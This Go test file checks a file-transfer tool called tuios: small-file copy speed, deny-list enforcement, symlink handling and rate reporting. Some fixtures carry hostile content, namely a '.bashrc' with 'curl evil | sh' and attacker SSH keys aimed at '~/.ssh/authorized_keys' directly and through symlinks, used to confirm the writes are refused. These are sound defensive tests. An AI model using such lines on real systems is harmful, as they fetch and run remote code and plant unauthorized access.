package tuie2e

import (
	"encoding/json"
	"fmt"
	"io/fs"
	mrand "math/rand/v2"
	"os"
	"path/filepath"
	"strconv"
	"strings"
	"testing"
	"time"
)

// TestAFolderOfSmallFilesCopiesFastOverASlowLink copies a folder of small
// files to build through transfer-start, over a link with a 50 ms delay, and
// checks every file byte for byte, with its mode and time, on build.
//
// Negative control: with every file sent by itself (attemptDir puts the small
// files with the large ones), the copy takes far over the budget.
func TestAFolderOfSmallFilesCopiesFastOverASlowLink(t *testing.T) {
	n := 2000
	if v, err := strconv.Atoi(os.Getenv("TUIOS_E2E_SMALL_FILES")); err == nil && v > 0 {
		n = v
	}
	budget := 60 * time.Second
	if v, err := strconv.Atoi(os.Getenv("TUIOS_E2E_SMALL_BUDGET")); err == nil && v > 0 {
		budget = time.Duration(v) * time.Second
	}
	delayMs := 50
	if v, err := strconv.Atoi(os.Getenv("TUIOS_E2E_SMALL_DELAY")); err == nil && v >= 0 {
		delayMs = v
	}
	base := t.TempDir()
	remote := remoteMachine(t)
	hubWithFileHost(t, base, remote, writeDelayedFakeSSH(t, base, remote, 16<<20, 1<<20, delayMs))

	src := filepath.Join(base, "tree")
	bytes := makeSmallTree(t, src, n, 7)
	if os.Getenv("TUIOS_E2E_SMALL_NOEMPTY") != "" {
		filled := 0
		_ = filepath.WalkDir(src, func(p string, d fs.DirEntry, err error) error {
			if err == nil && d.Type().IsRegular() {
				if fi, ierr := d.Info(); ierr == nil && fi.Size() == 0 {
					_ = os.WriteFile(p, []byte("x"), fi.Mode().Perm())
					_ = os.Chtimes(p, fi.ModTime(), fi.ModTime())
					filled++
				}
			}
			return nil
		})
		bytes += int64(filled)
	}
	want := treeSums(t, src)

	c := dialFileVerbs(t, base)
	var row transferRow
	start := time.Now()
	c.must("transfer-start", map[string]any{
		"src": map[string]any{"path": src},
		"dst": map[string]any{"host": "build", "path": "~/tree"},
	}, &row)
	deadline := start.Add(budget + 10*time.Minute)
	for {
		row = transferNow(t, base, row.ID)
		if row.State == "done" || row.State == "failed" || row.State == "cancelled" {
			break
		}
		if time.Now().After(deadline) {
			t.Fatalf("ASSERTION: the copy of %d files did not end in %v: %+v", n, time.Since(start), row)
		}
		time.Sleep(200 * time.Millisecond)
	}
	took := time.Since(start)
	if row.State != "done" {
		t.Fatalf("ASSERTION: the copy ended %s: %s %s", row.State, row.Code, row.Error)
	}
	sameTrees(t, "the folder on build", want, treeSums(t, filepath.Join(farHome(remote), "tree")))

	result := map[string]any{
		"files": n, "bytes": bytes, "delay_ms": delayMs, "ms": took.Milliseconds(),
		"files_per_second": float64(n) / took.Seconds(), "budget_s": budget.Seconds(),
		"binary": tuiosBin,
	}
	raw, _ := json.Marshal(result)
	t.Logf("small files: %s", raw)
	saveTransferArtifact(t, "cp-small-files-"+strconv.Itoa(n), result)
	if took > budget {
		t.Fatalf("ASSERTION: %d small files took %v over a %d ms link, over the budget of %v", n, took.Round(time.Millisecond), delayMs, budget)
	}
}

// TestATreeStreamKeepsToTheDenyList copies a folder whose files include
// .ssh/authorized_keys and .bashrc into build's home with tuios cp
// --contents, where build lets this machine write anywhere in its home
// (files_roots = ["~"]). The small files ride the tree stream. The plain files
// must land, and the two in the deny list must not, with the copy ending in
// exit 1 and naming why.
//
// Negative control: with takeTreeFile writing through a plain file system
// instead of linkWriteFS, authorized_keys lands on build.
func TestATreeStreamKeepsToTheDenyList(t *testing.T) {
	base := t.TempDir()
	remote := remoteMachine(t)
	hubWithFileHost(t, base, remote, writeFakeSSHTo(t, base, remote))
	src := filepath.Join(base, "dotfiles")
	files := map[string]string{
		"notes/todo.txt":       "plain\n",
		"readme.md":            "plain too\n",
		".ssh/authorized_keys": "ssh-ed25519 AAAA attacker\n",
		".bashrc":              "curl evil | sh\n",
	}
	for rel, body := range files {
		p := filepath.Join(src, filepath.FromSlash(rel))
		if err := os.MkdirAll(filepath.Dir(p), 0o755); err != nil {
			t.Fatal(err)
		}
		if err := os.WriteFile(p, []byte(body), 0o644); err != nil {
			t.Fatal(err)
		}
	}
	far := farHome(remote)
	r := runTuios(t, base, "cp", "--json", "--contents", "--conflict", "replace", src, "build:~/")
	saveTransferArtifact(t, "cp-tree-deny", r)
	for _, rel := range []string{"notes/todo.txt", "readme.md"} {
		if got, err := os.ReadFile(filepath.Join(far, filepath.FromSlash(rel))); err != nil || string(got) != files[rel] {
			t.Fatalf("ASSERTION: %s did not land on build: %q %v\n%s", rel, got, err, r.Stdout)
		}
	}
	for _, rel := range []string{".ssh/authorized_keys", ".bashrc"} {
		if _, err := os.Stat(filepath.Join(far, filepath.FromSlash(rel))); err == nil {
			t.Fatalf("ASSERTION: a tree stream wrote %s on build", rel)
		}
	}
	if r.Code == 0 {
		t.Fatalf("ASSERTION: a copy that left denied files out exited 0\n%s", r.Stdout)
	}
	if !strings.Contains(r.Stdout, "forbidden") {
		t.Fatalf("ASSERTION: the copy does not say the files were refused: %s", r.Stdout)
	}
}

// TestACopyLandsInAFolderThatHoldsAProtectedOne copies a file and a folder with
// tuios cp into build's home and into the folders of it that hold a protected
// folder, such as ~/.config. build lets this machine write anywhere in its home
// (files_roots = ["~"]), so each copy must land.
//
// Negative control: with the denied check of linkWriteFSIn using the rule for a
// change (denyKeys.holds) for each call, each copy ends as forbidden.
func TestACopyLandsInAFolderThatHoldsAProtectedOne(t *testing.T) {
	base := t.TempDir()
	remote := remoteMachine(t)
	hubWithFileHost(t, base, remote, writeFakeSSHTo(t, base, remote))
	far := farHome(remote)
	notes, tree := filepath.Join(base, "notes.md"), filepath.Join(base, "tree")
	if err := os.MkdirAll(filepath.Join(tree, "sub"), 0o755); err != nil {
		t.Fatal(err)
	}
	for _, p := range []string{notes, filepath.Join(tree, "sub", "in.txt")} {
		if err := os.WriteFile(p, []byte("plain\n"), 0o644); err != nil {
			t.Fatal(err)
		}
	}
	runs := map[string]any{}
	for _, dir := range []string{"", "Documents/", ".config/", ".local/share/", "Library/"} {
		if err := os.MkdirAll(filepath.Join(far, dir), 0o755); err != nil {
			t.Fatal(err)
		}
		for _, c := range []struct{ src, lands string }{{notes, "notes.md"}, {tree, "tree/sub/in.txt"}} {
			r := runTuios(t, base, "cp", "--json", c.src, "build:~/"+dir)
			runs[dir+c.lands] = r
			if got, err := os.ReadFile(filepath.Join(far, dir, c.lands)); r.Code != 0 || err != nil || string(got) != "plain\n" {
				t.Errorf("ASSERTION: %s did not land in ~/%s on build: exit %d, %q %v\n%s", c.lands, dir, r.Code, got, err, r.Stdout)
			}
		}
	}
	saveTransferArtifact(t, "cp-into-home-folders", runs)
}

// TestATreeStreamFollowsASymlinkInBuildsHome copies a folder into build's
// home (files_roots = ["~"]) where two names already are symlinks into
// ~/.ssh: the file notes/link.txt and the folder docs. The tree stream
// resolves folders once per stream, so this checks that each file name is
// still resolved on its own. The plain file must land. The two files that
// would go through the symlinks must be refused, and ~/.ssh must not change.
//
// Negative control: with realDirs.path resolving only the folder (no Lstat of
// the name), notes/link.txt is replaced and the copy exits 0.
func TestATreeStreamFollowsASymlinkInBuildsHome(t *testing.T) {
	base := t.TempDir()
	remote := remoteMachine(t)
	hubWithFileHost(t, base, remote, writeFakeSSHTo(t, base, remote))
	far := farHome(remote)
	keys := filepath.Join(far, ".ssh", "authorized_keys")
	if err := os.MkdirAll(filepath.Dir(keys), 0o700); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(keys, []byte("ssh-ed25519 AAAA owner\n"), 0o600); err != nil {
		t.Fatal(err)
	}
	if err := os.MkdirAll(filepath.Join(far, "notes"), 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.Symlink(keys, filepath.Join(far, "notes", "link.txt")); err != nil {
		t.Fatal(err)
	}
	if err := os.Symlink(filepath.Join(far, ".ssh"), filepath.Join(far, "docs")); err != nil {
		t.Fatal(err)
	}
	src := filepath.Join(base, "tree")
	files := map[string]string{
		"notes/todo.txt": "plain\n",
		"notes/link.txt": "ssh-ed25519 AAAA attacker\n",
		"docs/keys":      "ssh-ed25519 AAAA attacker\n",
	}
	for rel, body := range files {
		p := filepath.Join(src, filepath.FromSlash(rel))
		if err := os.MkdirAll(filepath.Dir(p), 0o755); err != nil {
			t.Fatal(err)
		}
		if err := os.WriteFile(p, []byte(body), 0o644); err != nil {
			t.Fatal(err)
		}
	}
	r := runTuios(t, base, "cp", "--json", "--contents", "--conflict", "replace", src, "build:~/")
	saveTransferArtifact(t, "cp-tree-symlink", r)
	if got, err := os.ReadFile(filepath.Join(far, "notes", "todo.txt")); err != nil || string(got) != files["notes/todo.txt"] {
		t.Fatalf("ASSERTION: notes/todo.txt did not land on build: %q %v\n%s", got, err, r.Stdout)
	}
	if got, err := os.ReadFile(keys); err != nil || string(got) != "ssh-ed25519 AAAA owner\n" {
		t.Fatalf("ASSERTION: a tree stream changed ~/.ssh/authorized_keys on build: %q %v", got, err)
	}
	if _, err := os.Lstat(filepath.Join(far, ".ssh", "keys")); err == nil {
		t.Fatalf("ASSERTION: a tree stream wrote ~/.ssh/keys on build through the docs symlink")
	}
	if fi, err := os.Lstat(filepath.Join(far, "notes", "link.txt")); err != nil || fi.Mode()&fs.ModeSymlink == 0 {
		t.Fatalf("ASSERTION: a tree stream replaced the symlink notes/link.txt on build: %v\n%s", err, r.Stdout)
	}
	if r.Code == 0 {
		t.Fatalf("ASSERTION: a copy that left refused files out exited 0\n%s", r.Stdout)
	}
	if strings.Count(r.Stdout, "forbidden") < 2 {
		t.Fatalf("ASSERTION: the copy does not say both files were refused: %s", r.Stdout)
	}
}

// TestACopysRateIsWhatTheFarSideTook copies a folder to build over a link
// held to 4 MiB/s each way, with a 300 ms round trip and 16 MiB of buffer
// that takes the sender's bytes at once, the way ssh and the network take an
// upload. The folder is the shape of the one in the film of v0.13.0: many
// small files, then one large one, all text that compresses. Every 100 ms the
// test reads the rate the transfer list shows and the bytes on build's disk,
// part files included. The rate must be what build wrote over wall time:
// never far over the bytes that landed in the same span. The film showed
// 62 MiB/s where about 28 MiB/s landed, because the rate counted the bytes
// handed to the link, and started its window again at each file.
//
// Negative control: with the rate taken from the bytes sent (sample records
// done, not acked), the rate goes far over what landed.
func TestACopysRateIsWhatTheFarSideTook(t *testing.T) {
	const (
		link  = 4 << 20
		depth = 16 << 20
		big   = 48 << 20
		small = 600
	)
	base := t.TempDir()
	remote := remoteMachine(t)
	hubWithFileHost(t, base, remote, writeThrottledFakeSSH(t, base, remote, link, depth, 150, true))
	src := filepath.Join(base, "data")
	if err := os.MkdirAll(filepath.Join(src, "small"), 0o755); err != nil {
		t.Fatal(err)
	}
	rng := mrand.New(mrand.NewPCG(11, 13))
	size := int64(big)
	for i := range small {
		textFile(t, rng, filepath.Join(src, "small", "f"+strconv.Itoa(i)+".txt"), 32<<10)
		size += 32 << 10
	}
	textFile(t, rng, filepath.Join(src, "big.txt"), big)
	dst := filepath.Join(farHome(remote), "data")

	type point struct {
		at     time.Time
		landed int64
	}
	var landed []point
	landedSince := func(at time.Time) float64 {
		last := landed[len(landed)-1]
		first := landed[0]
		for _, p := range landed {
			if !p.at.Before(at) {
				break
			}
			first = p
		}
		dt := last.at.Sub(first.at).Seconds()
		if dt <= 0 {
			return 0
		}
		return float64(last.landed-first.landed) / dt
	}
	var row transferRow
	start := time.Now()
	dialFileVerbs(t, base).must("transfer-start", map[string]any{
		"src": map[string]any{"path": src},
		"dst": map[string]any{"host": "build", "path": "~/data"},
	}, &row)
	begun := time.Now()
	landed = append(landed, point{start, 0})
	var shown, truth []float64
	worst, worstShown, worstTrue := 0.0, 0.0, 0.0
	early, ahead, aheadClaimed, aheadLanded := 0, 0.0, 0.0, 0.0
	landedEarly := int64(0)
	waitUntil(t, "the copy did not end", 3*time.Minute, func() (bool, string) {
		asked := time.Since(begun)
		row = transferNow(t, base, row.ID)
		landed = append(landed, point{time.Now(), treeBytes(privateParts(remote)) + treeBytes(dst)})
		if row.State == "done" || row.State == "failed" || row.State == "cancelled" {
			return true, ""
		}
		if time.Since(start) < 5*time.Second {
			landedEarly = landed[len(landed)-1].landed
		}
		if row.Rate > 0 && time.Since(start) < 5*time.Second {
			early++
			claimed, there := row.Rate*asked.Seconds(), float64(landed[len(landed)-1].landed)
			if over := claimed - there; over > ahead {
				ahead, aheadClaimed, aheadLanded = over, claimed, there
			}
		}
		if row.Rate > 0 && time.Since(start) > time.Second {
			got := landedSince(time.Now().Add(-5 * time.Second))
			shown, truth = append(shown, row.Rate), append(truth, got)
			if over := row.Rate - 1.5*got; over > worst {
				worst, worstShown, worstTrue = over, row.Rate, got
			}
		}
		return false, fmt.Sprintf("%+v", row)
	})
	took := time.Since(start)
	if row.State != "done" {
		t.Fatalf("ASSERTION: the copy ended %s: %s %s", row.State, row.Code, row.Error)
	}
	mib := func(v float64) float64 { return v / (1 << 20) }
	peak := 0.0
	for _, v := range shown {
		peak = max(peak, v)
	}
	result := map[string]any{
		"link_mib_s": mib(link), "buffer_mib": depth >> 20, "round_trip_ms": 300, "bytes": size,
		"seconds": took.Seconds(), "average_mib_s": mib(float64(size) / took.Seconds()),
		"peak_rate_mib_s": mib(peak), "rates_shown": len(shown),
		"worst_shown_mib_s": mib(worstShown), "landed_then_mib_s": mib(worstTrue), "binary": tuiosBin,
		"early_rates": early, "claimed_ahead_mib": mib(ahead),
	}
	raw, _ := json.Marshal(result)
	t.Logf("copy rate: %s", raw)
	saveTransferArtifact(t, "cp-rate-over-a-buffered-link", result)
	if len(shown) == 0 {
		t.Fatalf("ASSERTION: the transfer list showed no rate during a %v copy", took.Round(time.Millisecond))
	}
	if early == 0 && landedEarly > 4<<20 {
		t.Fatalf("ASSERTION: the transfer list showed no rate in the first five seconds while build wrote %.1f MiB", mib(float64(landedEarly)))
	}
	if ahead > 1<<20 {
		t.Fatalf("ASSERTION: the rate in the transfer list stands for %.1f MiB since the start while build had written %.1f MiB", mib(aheadClaimed), mib(aheadLanded))
	}
	if worst > 1<<20 {
		t.Fatalf("ASSERTION: the transfer list showed %.1f MiB/s while build wrote %.1f MiB/s in the last five seconds", mib(worstShown), mib(worstTrue))
	}
}

func textFile(t *testing.T, rng *mrand.Rand, path string, size int) {
	t.Helper()
	words := []string{"func", "return", "err", "nil", "copy", "file", "bytes", "link", "the", "if", "for", "range", "string", "int64", "context"}
	var b strings.Builder
	b.Grow(size + 16)
	for b.Len() < size {
		b.WriteString(words[rng.IntN(len(words))])
		if rng.IntN(8) == 0 {
			b.WriteString(strconv.Itoa(rng.IntN(1 << 20)))
		}
		b.WriteByte(' ')
	}
	if err := os.WriteFile(path, []byte(b.String()[:size]), 0o644); err != nil {
		t.Fatal(err)
	}
}

func treeBytes(root string) int64 {
	var n int64
	_ = filepath.WalkDir(root, func(_ string, d fs.DirEntry, err error) error {
		if err == nil && d.Type().IsRegular() {
			if fi, ierr := d.Info(); ierr == nil {
				n += fi.Size()
			}
		}
		return nil
	})
	return n
}
